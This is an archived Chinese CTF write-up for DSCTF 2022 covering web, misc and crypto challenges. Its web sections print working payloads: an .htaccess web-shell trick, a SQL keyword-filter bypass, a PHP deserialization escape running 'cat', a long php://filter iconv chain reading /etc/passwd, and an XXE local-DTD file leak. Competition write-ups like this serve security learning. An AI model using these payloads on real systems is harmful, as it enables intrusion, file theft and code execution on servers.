---
title: DSCTF webwriteup→
author: kveln
blog_name: guokeya.github.io
blog_url: https://guokeya.github.io/
source_url: https://guokeya.github.io/post/lhogMO5Iq
published_at: '2022-07-17'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- CTF
- Web安全
summary: 强国杯writeup
license: 版权归原作者所有
content_hash: sha256:20221ff639f652c8c3c4a78cf25f4b5dfcde11f76016393a99ad36251e187ea2
---

> **原文标题**：DSCTF webwriteup→
> **作者 / 博客**：kveln（[guokeya.github.io](https://guokeya.github.io/)）
> **原文链接**：<https://guokeya.github.io/post/lhogMO5Iq>
> **发布日期**：2022-07-17 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 前言

属于是万年老二了

![](https://c.img.dasctf.com/images/2022717/1658029672795-baf93f64-e374-4e95-8867-bf2fc359ea96.png)

#Esc@pE_ASt
`https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/`
拿上面exp改下就行

```
@eval
@input
async def init():
    return 1
--QGB
```

![](https://c.img.dasctf.com/images/2022717/1658055762160-02e30822-5102-4861-85f6-95dc12d1fba7.png)

# upload_lol

.htaccess

```
AddType application/x-httpd-php .wuwu
php_value auto_append_file "php://filter/convert.base64-decode/resource=shell.wuwu"
```

再写个shell.wuwu。base64一句话

/var/flag

# file_sql_new

select替换为空

union selselectect 一把嗦

# ezpop_new

反序列化逃逸。

```
<?php
class Alice{
    public function __construct($c){
        $this->c=$c;
    }
}
class Bob{
    public $flag=True;
}

echo(serialize(new ALice(new Bob())));
```

```
?pop=O:5:"Alice":1:{s:1:"c";O:3:"Bob":1:{s:4:"flag";b:1;}&someone=
flagflagflagflagflagflagflagflagflagflagflagflagflagflagflagflagflagfopen;cat /fla?";s:5:"phone";O:9:"PingUtils":0:{}}
```

# ezweb_new

```
老姿势。unicode 字符串+filter构造一句话
http://47.94.151.201:31863/?%E2%80%AEimaohw?%E2%81%A6%E2%81%A9%E2%81%A6whoami=php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.863.UTF-16|convert.iconv.ISO6937.UTF16LE|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.CP866.CSUNICODE|convert.iconv.CSISOLATIN5.ISO_6937-2|convert.iconv.CP950.UTF-16BE|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.865.UTF16|convert.iconv.CP901.ISO6937|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.SE2.UTF-16|convert.iconv.CSIBM1161.IBM-932|convert.iconv.MS932.MS936|convert.iconv.BIG5.JOHAB|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.851.UTF-16|convert.iconv.L1.T.618BIT|convert.iconv.ISO-IR-103.850|convert.iconv.PT154.UCS4|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.IBM869.UTF16|convert.iconv.L3.CSISO90|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90|convert.iconv.CSA_T500.L4|convert.iconv.ISO_8859-2.ISO-IR-103|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.863.UTF-16|convert.iconv.ISO6937.UTF16LE|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.INIS.UTF16|convert.iconv.CSIBM1133.IBM943|convert.iconv.GBK.BIG5|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.863.UNICODE|convert.iconv.ISIRI3342.UCS4|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.865.UTF16|convert.iconv.CP901.ISO6937|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.SE2.UTF-16|convert.iconv.CSIBM1161.IBM-932|convert.iconv.MS932.MS936|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.INIS.UTF16|convert.iconv.CSIBM1133.IBM943|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.CP869.UTF-32|convert.iconv.MACUK.UCS4|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.ISO88597.UTF16|convert.iconv.RK1048.UCS-4LE|convert.iconv.UTF32.CP1167|convert.iconv.CP9066.CSUCS4|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90|convert.iconv.CSA_T500.L4|convert.iconv.ISO_8859-2.ISO-IR-103|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90|convert.iconv.CSA_T500-1983.UCS-2BE|convert.iconv.MIK.UCS2|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.CSIBM1161.UNICODE|convert.iconv.ISO-IR-156.JOHAB|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.L5.UTF-32|convert.iconv.ISO88594.GB13000|convert.iconv.CP950.SHIFT_JISX0213|convert.iconv.UHC.JOHAB|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.863.UNICODE|convert.iconv.ISIRI3342.UCS4|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.JS.UNICODE|convert.iconv.L4.UCS2|convert.iconv.UCS-4LE.OSF05010001|convert.iconv.IBM912.UTF-16LE|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.MAC.UTF16|convert.iconv.L8.UTF16BE|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.SE2.UTF-16|convert.iconv.CSIBM1161.IBM-932|convert.iconv.MS932.MS936|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.CP367.UTF-16|convert.iconv.CSIBM901.SHIFT_JISX0213|convert.iconv.UHC.CP1361|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.L5.UTF-32|convert.iconv.ISO88594.GB13000|convert.iconv.CP949.UTF32BE|convert.iconv.ISO_69372.CSIBM921|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.CP861.UTF-16|convert.iconv.L4.GB13000|convert.iconv.BIG5.JOHAB|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.L5.UTF-32|convert.iconv.ISO88594.GB13000|convert.iconv.BIG5.SHIFT_JISX0213|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.MAC.UTF16|convert.iconv.L8.UTF16BE|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.CSGB2312.UTF-32|convert.iconv.IBM-1161.IBM932|convert.iconv.GB13000.UTF16BE|convert.iconv.864.UTF-32LE|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.L4.UTF32|convert.iconv.CP1250.UCS-2|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.IBM869.UTF16|convert.iconv.L3.CSISO90|convert.iconv.UCS2.UTF-8|convert.iconv.CSISOLATIN6.UCS-4|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.MAC.UTF16|convert.iconv.L8.UTF16BE|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.INIS.UTF16|convert.iconv.CSIBM1133.IBM943|convert.iconv.IBM932.SHIFT_JISX0213|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90|convert.iconv.CSA_T500-1983.UCS-2BE|convert.iconv.MIK.UCS2|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.base64-decode/resource=/etc/passwd
```

ps有java。代理出来。是个xxe

tmp下写个dtd

```
<!ENTITY % condition "and | or | not | equal | contains | exists | subdomain-of">
<!ELEMENT pattern (%condition;)>
```

```
<?xml version="1.0" ?>
<!DOCTYPE message [
<!ENTITY % local_dtd SYSTEM "file:///tmp/1.dtd">
    <!ENTITY % condition 'aaa)>
        <!ENTITY &#x25; file SYSTEM "file:///flag">
        <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
        &#x25;eval;
        &#x25;error;
        <!ELEMENT aa (bb'>
    %local_dtd;
]>
<user>
            <username>flag</username>
            <password>root</password>
</user>
```

```
 iconv -f utf8 -t UTF-32LE  1.xml > 2.xml;proxychains python2 1.py 2.xml
```

![image-20220716161151670](https://c.img.dasctf.com/images/2022716/1657959113871-ac7c2b6a-439e-4528-b515-1f0cfbabe167.png)

# 大佬大佬

lsb+图片尺寸

![image-20220716093026701](https://c.img.dasctf.com/images/2022716/1657935035193-5f4e42cd-83dc-4069-81fe-5547bb21b136.png)

# 找找GIF

aaa拉高是bbb密码

bbb加gif文件头

![image-20220716161513826](https://c.img.dasctf.com/images/2022716/1657959315624-eec030d9-5b12-448a-b430-810a66d880a6.png)

# The fun picture

爆破密码

![image-20220716161549762](https://c.img.dasctf.com/images/2022716/1657959350057-ee346f45-c2d1-483f-a86c-9f9e78aa56fe.png)

加png文件头

扫描二维码base64

# Welcome_to_QGB

base64

# B@tCh

https://blog.csdn.net/Hunter98234/article/details/108672926

改改脚本

![image-20220716190047341](https://c.img.dasctf.com/images/2022716/1657969256536-2c4b6ae0-7f6e-48ca-8c5b-3809e2556790.png)

把原来url的逻辑去掉。从第九个字符开始

![image-20220716190107814](https://c.img.dasctf.com/images/2022716/1657969268623-7dba8f81-5f5b-4e93-b2cd-c97d46abb51d.png)

# babyRSA

网上很多pqec直接嗦的脚本。跑不起来。

报错

```
ZeroDivisionError: invert() no inverse exists
```

```
搜到gcd(e,phi)发现是3。
直接带入
d = gmpy2.invert(e//3, phi_n)
```

后面e就=3低指数

```
https://xz.aliyun.com/t/2446#toc-15
```

![image-20220716210406408](https://c.img.dasctf.com/images/2022716/1657976648636-b9c7fd89-1193-4b19-93a4-fd03b30f5cd3.png)

直接抄就完事了

```
import gmpy2
from Crypto.Util.number import long_to_bytes

p = 165183720742741436051373219716388644270093189046466421563632727622389425827620783096218651072108769567350808642169644915755493944233905573858905774991122631609402471527613272585988802294622263573574301013199411535656758222265554222107815469076608655188293263358371274025455477828555535371028164366376886408977
q = 120848273460784230746197749214740170558670241437030497317956826606952430354830550737450520592481405802317202852411775956584677841602475259120706429378240071206662182089399302414435162197602907213282222144680788273948123482886712835590321726087823477518087588076504167863011019333002124841000448268076303735731
e = 33
c = 10407733127291995335613764691145477155502676597183852092212444772475748406250517097288411248334115120781386833588013995106957807313657632637086223225958539244315092039575434338289689184523710991223212333496000621300008178955253701172159259970353872359828291763446333588873982621853358272632447440961028670921631505593309092190417674648927653583956106734654954561031328286272044755552317084498103486458373580383410475085969677647030080606373264155592552338785789990114607084241499363324045488462563945268471178702696791804080490936763759252660049728533344304874474003893472238560682850602644793844258072019357796047919
n = p * q
phi_n = (p - 1) * (q - 1)
d = gmpy2.invert(e // 3, phi_n)
c = pow(c, d, n)
for i in range(200000000):
    if gmpy2.iroot(c + n * i, 3)[1] == 1:
        res = gmpy2.iroot(c + n * i, 3)[0]
        print(long_to_bytes(res))
```

下一篇：
[DSCTF webwriteup→](https://guokeya.github.io/post/q21l4TNA-/)

Copyright ©
[Powered by Gridea](https://github.com/getgridea/gridea)

[▲](#)
